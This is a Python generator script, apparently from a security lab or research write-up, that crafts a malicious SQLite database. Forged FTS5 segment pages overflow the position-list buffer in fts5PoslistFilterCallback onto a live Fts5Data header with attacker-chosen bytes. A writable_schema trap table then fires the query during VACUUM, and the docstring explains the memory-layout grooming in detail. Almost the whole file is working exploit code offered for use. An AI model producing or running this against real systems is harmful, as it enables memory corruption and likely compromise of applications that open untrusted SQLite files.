#!/usr/bin/env python3
"""fce5d43893 lab generator: controlled overflow of fts5PoslistFilterCallback
(SQLite 3.53/3.54) into the live Fts5Data (pData) of an outer prefix cursor.

Mechanism (see RAPPORT.md):
  - tx is an FTS5 table whose index is replaced by forged segment pages.  The
    query tx('c0 : a') selects column 0, so fts5SegiterPoslist() uses
    fts5PoslistFilterCallback and grows pIter->poslist to nSpace=4096.
  - The forged position list (declared nPos=4088) is split into leaf chunks
    whose skips overshoot nChunk: page 1 appends 1016 bytes, 8 one-byte
    chunks append 9 bytes each (overshoot 8), a 3002-byte chunk appends 3008
    (overshoot 6) => exactly 4096 bytes.  A final 64-byte chunk then lands at
    out.p+4096 and writes 70 bytes: its first 16 bytes are the chosen Fts5Data
    header {u8 *p; int nn; int szLeaf}.
  - ty is a normal FTS5 table ('a*' prefix query, R=175, corrupt poslists)
    whose merged doclist Fts5Data request is 4056 -> XZone bin 4096.
  - page_size=1024 moves pTmpSpace out of bin 4096.  In the 16 KiB tiny chunk
    of bin 4096 the layout during the query is:
        bidx0 Vdbe aOp (4000) | bidx1 s.doclist -> freed -> tx pBuf |
        bidx2 ty pData (4056, live) | bidx3 free
    CROSS JOIN forces ty outer: ty's pData is allocated before tx runs, the
    freed s.doclist block is reused for tx pBuf (tiny freelist LIFO), so
    out.p+4096 == pData.
  - After the overwrite, ty decodes its next doclist entry from the forged
    p/nn/szLeaf (e.g. a fake leaf at a known address) and its y.rowid value
    is copied into the pwn table of the VACUUM output database.

Usage: gen_over.py <out.db> --header-hex <32 hex> [--tyr 175] [--tiny-n 8]
                    [--delta-rows] [--query SQL]
No external sqlite3 CLI needed (Python sqlite3 with FTS5, e.g. 3.45+).
"""
import argparse, os, sqlite3, sys

A = 0x7FFFFF00
B = 1
D = A + B
SEGID = 42

PAGE1 = bytes.fromhex("00000400" "023061" "01BF70") + b"\x80" * 1015 + bytes.fromhex("04877C")

def seg_rowid(pgno): return (SEGID << 37) + pgno

def wrvar(v):
    if v < 0: v &= (1 << 64) - 1
    if v <= 0x7f: return bytes([v])
    if v > (1 << 56) - 1:
        out = [v & 0xff]; v >>= 8
        for _ in range(8):
            out.append((v & 0x7f) | 0x80); v >>= 7
        return bytes(reversed(out))
    g = []
    while v: g.append(v & 0x7f); v >>= 7
    g.reverse()
    return bytes([(x | 0x80) for x in g[:-1]] + [g[-1]])

def rdvar(b, i):
    v = 0; n = 0
    while True:
        c = b[i + n]; n += 1
        if n <= 8: v = (v << 7) | (c & 0x7f)
        else: v = (v << 8) | c
        if not (c & 0x80): break
        if n >= 9: break
    return v, n

def structure(pgno_last, segid=SEGID):
    b = bytes(4) + wrvar(1) + wrvar(1) + wrvar(1)   # cookie, nLevel, nSegment, nWriteCounter
    b += wrvar(0) + wrvar(1)                         # nMerge, nTotal
    b += wrvar(segid) + wrvar(1) + wrvar(pgno_last)  # segid, pgnoFirst, pgnoLast
    return b

def tiny_page(byte=0x80):
    # szLeaf=5: one declared chunk byte + 7 continuation bytes + 0x00.
    # 3.53.0 (while(pChunk[i]&0x80)i++; i++;) and 3.54.0 (fts5IndexSkipVarint
    # 9-byte cap) both read 9 bytes -> append 9, overshoot 8.
    return (5).to_bytes(4, "big") + bytes([byte]) + b"\x80" * 7 + b"\x00"

def big_chunk_page(nchunk, overshoot):
    # final varint starts at nChunk-2: two 0x80 inside the chunk, then
    # overshoot-1 continuation bytes + 0x00 past szLeaf.
    assert nchunk >= 2 and overshoot >= 1
    head = b"\x00" * (nchunk - 2) + b"\x80\x80"
    tail = b"\x80" * (overshoot - 1) + b"\x00"
    return (4 + nchunk).to_bytes(4, "big") + head + tail

def payload_page(hdr16, nchunk=64):
    assert len(hdr16) == 16 and nchunk >= 17
    # content: hdr16, zeros, final byte 0x80; past szLeaf: 5 x 0x80 + 0x00
    # -> final varint crosses the boundary, overshoot 6.
    content = hdr16 + b"\x00" * (nchunk - 17) + b"\x80"
    tail = b"\x80" * 5 + b"\x00"
    return (4 + nchunk).to_bytes(4, "big") + content + tail

def build_pages(hdr16, tiny_n=8):
    pages = [PAGE1]
    pages += [tiny_page() for _ in range(tiny_n)]
    pages.append(big_chunk_page(3002, 6))
    pages.append(payload_page(hdr16, 64))
    return pages

def parse_leaf2(b):
    nn = len(b); sz = (b[2] << 8) | b[3]
    i = sz; offs = []; cur = 0
    while i < nn:
        v, n = rdvar(b, i); i += n; cur += v; offs.append(cur)
    terms = []; prev = b""
    for ti, off in enumerate(offs):
        i = off
        if ti == 0:
            nNew, n = rdvar(b, i); i += n; term = b[i:i+nNew]; i += nNew
        else:
            nKeep, n = rdvar(b, i); i += n
            nNew, n = rdvar(b, i); i += n
            term = prev[:nKeep] + b[i:i+nNew]; i += nNew
        prev = term
        end = offs[ti + 1] if ti + 1 < len(offs) else sz
        entries = []; rowid = 0
        while i < end:
            estart = i
            d, n = rdvar(b, i); i += n; rowid += d
            s, n = rdvar(b, i); i += n
            npos = s >> 1; nsize = s & 1
            entries.append((estart, rowid, npos, nsize, i, i + npos))
            i += npos
        terms.append((term, entries))
    return sz, offs, terms

def make_ty(con, tname="ty", R=175, pgsz=65536):
    """Same table as xzone-exploit gen_two.make_table + corrupt_table."""
    con.execute("CREATE VIRTUAL TABLE %s USING fts5(c0, content='')" % tname)
    con.execute("INSERT INTO %s(%s,rank) VALUES('pgsz', %d)" % (tname, tname, pgsz))
    items = []
    for i in range(1, R + 1):
        s = i * D
        items.append((s, 'aa ab'))
        items.append((s + A, 'aa'))
    items.append(((R + 1) * D, 'ab'))
    for rid, txt in sorted(items):
        con.execute("INSERT INTO %s(rowid,c0) VALUES(?,?)" % tname, (rid, txt))
    con.commit()
    # corrupt_table: every 1-byte position list becomes 0x01
    rows = list(con.execute("SELECT id, block FROM %s WHERE id > 16 ORDER BY id" % (tname + "_data")))
    npatched = 0
    for id_, b in rows:
        b = bytearray(b)
        sz, offs, terms = parse_leaf2(bytes(b))
        for term, entries in terms:
            if term not in (b'0aa', b'0ab'): continue
            for (estart, rowid, npos, nsize, poff, pend) in entries:
                if npos == 1:
                    b[poff] = 0x01; npatched += 1
        con.execute("UPDATE %s SET block=? WHERE id=?" % (tname + "_data"), (bytes(b), id_))
    con.commit()
    return npatched

def add_trap(con, query):
    con.execute("CREATE VIEW pwn AS SELECT 1 AS z")
    con.execute("PRAGMA writable_schema=ON")
    con.execute("INSERT INTO sqlite_schema(type,name,tbl_name,rootpage,sql) VALUES('table','pwn','pwn',2,?)",
                ("CREATE TABLE IF NOT EXISTS pwn AS %s" % query,))
    con.commit()

def build(out, hdr16, tyr=175, tiny_n=8, query=None, pagesize=1024):
    if os.path.exists(out): os.remove(out)
    con = sqlite3.connect(out)
    con.execute("PRAGMA page_size=%d" % pagesize)
    con.execute("CREATE VIRTUAL TABLE tx USING fts5(c0, c1)")
    con.execute("INSERT INTO tx(c0,c1) VALUES('a','x')")
    con.commit()
    if tyr > 0: make_ty(con, "ty", tyr)
    pages = build_pages(hdr16, tiny_n)
    con.execute("DELETE FROM tx_idx"); con.execute("DELETE FROM tx_data")
    rows = [(10, structure(len(pages))), (seg_rowid(1), pages[0])]
    for i, blk in enumerate(pages[1:], start=2):
        rows.append((seg_rowid(i), blk))
    con.executemany("INSERT INTO tx_data(id, block) VALUES(?,?)", rows)
    con.commit()
    q = query or "SELECT y.rowid FROM ty('a*') AS y CROSS JOIN tx('c0 : a') AS x"
    add_trap(con, q)
    con.close()
    return pages

def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("out")
    ap.add_argument("--header-hex", required=True)
    ap.add_argument("--tyr", type=int, default=175)
    ap.add_argument("--tiny-n", type=int, default=8)
    ap.add_argument("--query", default=None)
    a = ap.parse_args()
    hdr = bytes.fromhex(a.header_hex)
    assert len(hdr) == 16, "header must be 16 bytes"
    pages = build(a.out, hdr, a.tyr, a.tiny_n, a.query)
    print("built %s pages=%d header=%s" % (a.out, len(pages), hdr.hex()))

if __name__ == "__main__":
    main()
